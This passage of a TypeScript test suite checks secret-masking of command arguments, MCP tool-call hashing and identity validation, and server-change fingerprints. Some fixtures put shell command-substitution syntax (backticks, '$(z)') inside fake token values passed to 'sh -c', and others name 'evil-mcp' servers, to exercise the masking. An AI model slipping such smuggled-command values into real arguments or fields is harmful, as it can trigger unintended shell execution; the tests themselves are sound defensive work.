    // Both kinds closed: the span of both stays.
    expect(await same(['sh', '-c', '{"token":"FA`x`y$(z)KE"}'])).toEqual(['sh', '-c', '{"token":"[secret]`x`y$(z)[secret]"}']);
  });
  it('masks a value with an odd number of ` whole: sh runs none of it', async () => {
    expect(await same(['sh', '-c', 'tool', '{"password":"FAKE`a`b`pw"}'])).toEqual(['sh', '-c', 'tool', '{"password":"[secret]"}']);
    expect(await same(['sh', '-c', '{"token":"FA`x`KE"}'])).toEqual(['sh', '-c', '{"token":"[secret]`x`[secret]"}']);
  });

  it('known collision S-15: a separator inside a URL password or query value masks the URL whole', async () => {
    for (const [good, evil] of [
      ['srv http://u:x;good-mcp@h', 'srv http://u:x;evil-mcp@h'],
      ['srv https://h/x?token=a;good-mcp', 'srv https://h/x?token=a;evil-mcp'],
    ]) {
      expect(await key(['sh', '-c', good ?? '']), good).toBe(await key(['sh', '-c', evil ?? '']));
    }
    // With no password or query value, the URL still tells them apart.
    expect(await key(['sh', '-c', 'srv http://a/b&good-mcp'])).not.toBe(await key(['sh', '-c', 'srv http://a/b&evil-mcp']));
  });

  it('treats 32 characters as a pass code and 31 as text, and knows clientkey and masterkey', async () => {
    expect(await same(['x', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p'])).toEqual(['x', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p']);
    expect((await same(['x', 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6']))[1]).toMatch(/^\[secret:[0-9a-f]{12}\]$/);
    expect(await same(['x', 'CLIENTKEY=FAKE1', 'masterkey=FAKE2', 'MY_SESSION_ID=FAKE3', 'MYSESSION_ID=work']))
      .toEqual(['x', 'CLIENTKEY=[secret]', 'masterkey=[secret]', 'MY_SESSION_ID=[secret]', 'MYSESSION_ID=work']);
  });
});

describe('names read lower case with no - or _', () => {
  const same = async (argv: string[]) => {
    const once = await maskArgv(argv);
    expect(await maskArgv(once)).toEqual(once);
    return once;
  };
  it('masks authorization however short its value and however it starts', async () => {
    expect(await same(['x', '{"headers":{"Authorization":"hunter22"}}'])).toEqual(['x', '{"headers":{"Authorization":"[secret]"}}']);
    expect(await same(['x', 'AUTHORIZATION=a', '--proxy-authorization', 'Token-FAKE'])).toEqual(['x', 'AUTHORIZATION=[secret]', '--proxy-authorization', '[secret]']);
  });
  it('masks sessionId', async () => {
    expect(await same(['x', 'sessionId=FAKE1', '{"sessionId":"FAKE2"}'])).toEqual(['x', 'sessionId=[secret]', '{"sessionId":"[secret]"}']);
  });
  it('masks session-id', async () => {
    expect(await same(['x', '--session-id', 'FAKE1', 'x-session-id=FAKE2'])).toEqual(['x', '--session-id', '[secret]', 'x-session-id=[secret]']);
  });
  it('masks session_id', async () => {
    expect(await same(['x', 'session_id=FAKE1', '--session_id=FAKE2'])).toEqual(['x', 'session_id=[secret]', '--session_id=[secret]']);
  });
  it('masks sessionid', async () => {
    expect(await same(['x', 'sessionid=FAKE1', 'SessionID=FAKE2'])).toEqual(['x', 'sessionid=[secret]', 'SessionID=[secret]']);
  });
  it('masks cookies written with an s', async () => {
    expect(await same(['x', '--cookies', 'FAKE1', 'COOKIES=FAKE2'])).toEqual(['x', '--cookies', '[secret]', 'COOKIES=[secret]']);
  });
  it('masks jsessionid', async () => {
    expect(await same(['x', 'JSESSIONID=FAKE1', 'JSessionId=FAKE2', 'j_session_id=FAKE3'])).toEqual(['x', 'JSESSIONID=[secret]', 'JSessionId=[secret]', 'j_session_id=[secret]']);
  });
  it('keeps session alone and names that only start with session', async () => {
    const plain = ['x', 'session=work', '--session', 'work', 'SESSION=work', 'sessionIdle=3', 'session_count=2', 'MYSESSION_ID=work'];
    expect(await same(plain)).toEqual(plain);
  });
});

describe('one call of a tool', () => {
  const mcp = { server_key: 'a'.repeat(32), tool: 'search.docs-v2', schema_hash: 'b'.repeat(64), args_sha256: 'c'.repeat(64),
    args_json: '{"query":"假資料","page_id":"page-1"}' };
  const asks = (extra: object = {}) =>
    bridgeEvent.safeParse({ type: 'action_request', level: 'A3', action: mcpAction(mcp), detail: '{}', mcp: { ...mcp, ...extra } }).success;

  it('is named by its server key and tool, and fits the action of a card', () => {
    expect(mcpAction(mcp)).toBe('mcp.' + 'a'.repeat(32) + '.search.docs-v2');
    const longest = { ...mcp, tool: 't'.repeat(128) };
    expect(mcpAction(longest).length).toBeLessThanOrEqual(200);
    expect(asks({ tool: longest.tool })).toBe(true);
  });

  it('hashes its arguments whatever the order of their names, and tells every other difference', async () => {
    // Worked out with Python's hashlib over {"a":1,"b":["x","y"]}.
    expect(await mcpArgsHash({ b: ['x', 'y'], a: 1 })).toBe('4af3259836a1c825190abb561173c89a9e564dd8933f61d69e10d9d94bf307d6');
    const all = await Promise.all([{ a: 1 }, { a: '1' }, { a: [1] }, { A: 1 }, {}, { a: 1, b: null }].map(mcpArgsHash));
    expect(new Set(all).size).toBe(all.length);
  });

  it('goes to the service with the whole identity and nothing else', () => {
    expect(asks()).toBe(true);
    for (const extra of [{ server_key: 'A'.repeat(32) }, { server_key: 'a'.repeat(31) }, { tool: 'a__b' }, { tool: '' }, { tool: 'a b' },
      { tool: 't'.repeat(129) }, { schema_hash: 'b'.repeat(63) }, { args_sha256: undefined }, { read_only: true },
      { args_json: undefined }, { args_json: 'x'.repeat(4001) }]) {
      expect(asks(extra), JSON.stringify(extra).slice(0, 80)).toBe(false);
    }
    expect(asks({ args_json: 'x'.repeat(4000) })).toBe(true);
  });

  it('may say which decision of the person turned the server on, and nothing that looks like an address or a key', () => {
    expect(asks({ accepted_id: 'Ab_-'.repeat(11) })).toBe(true);
    for (const accepted_id of ['', 'short', 'x'.repeat(65), 'me@example.test/0123', 'Bearer 0123456789abc', null, 7]) {
      expect(asks({ accepted_id }), String(accepted_id)).toBe(false);
    }
  });
});

describe('mcpReservedTarget', () => {
  it('keeps any stdio command named cua-driver for Computer Use, in any folder or case', () => {
    for (const argv of [['cua-driver'], ['/Applications/Brain Ripple.app/Contents/MacOS/cua-driver', 'mcp'],
      ['CUA-Driver'], ['C:\\tools\\cua-driver.exe'], ['./cua-driver', '--socket', '/tmp/x']]) {
      expect(mcpReservedTarget('stdio', JSON.stringify(argv)), JSON.stringify(argv)).toBe(true);
    }
  });

  it('leaves other commands, another program starting it, web servers and what is not an argv', () => {
    for (const target of [JSON.stringify(['cua-driver-notes']), JSON.stringify(['npx', 'cua-driver']),
      JSON.stringify(['sh', '-c', 'cua-driver']), JSON.stringify([]), '"cua-driver"', 'not json']) {
      expect(mcpReservedTarget('stdio', target), target).toBe(false);
    }
    expect(mcpReservedTarget('http', 'https://cua-driver.example.test:443/mcp')).toBe(false);
  });
});

// The same file is read by the App's test (mcp_change.rs); its hashes were worked out with Python's hashlib.
describe('mcpChangeFingerprint', () => {
  it.each(fingerprints)('is the one the App signs: $what', async ({ content, fingerprint, server_hash }) => {
    const read = mcpPrepared.parse(content);
    expect(read).toEqual(content);
    expect(await mcpChangeFingerprint(read)).toBe(fingerprint);
    expect(await mcpServerKey(read.server.transport, read.server.target)).toBe(server_hash);
  });

  it('every one of them is another', () => {
    expect(new Set(fingerprints.map((one) => one.fingerprint)).size).toBe(fingerprints.length);
  });

  it('is over the name without the white space around it, as the API keeps it and the App gets it', async () => {
    const [{ content, fingerprint }] = fingerprints as [typeof fingerprints[number]];
    const untidy = mcpChangeRequest.parse({ ...content, server: { ...content.server, name: ` ${content.server.name}\n` } });
    expect(await mcpChangeFingerprint(untidy)).toBe(fingerprint);
  });

  it('a mark is another change than an accept, and changes with its server, tool and format', async () => {
    const mark = { op: 'mark_readonly', server_key: '0'.repeat(32), tool: 'look', schema_hash: 'a'.repeat(64) } as const;
    // Python: sha256 of {"op":"mark_readonly","schema_hash":"aa…","server_key":"00…","tool":"look"}.
    expect(await mcpChangeFingerprint(mark)).toBe('82f16b4d9ae5b1ec3f257d334fcbb0224724eb2bed180a7821711fb21e7e435f');
    const others = await Promise.all([{ ...mark, tool: 'write' }, { ...mark, server_key: '1'.repeat(32) }, { ...mark, schema_hash: 'b'.repeat(64) }]
      .map(mcpChangeFingerprint));
    expect(new Set([await mcpChangeFingerprint(mark), ...others]).size).toBe(4);
  });
});
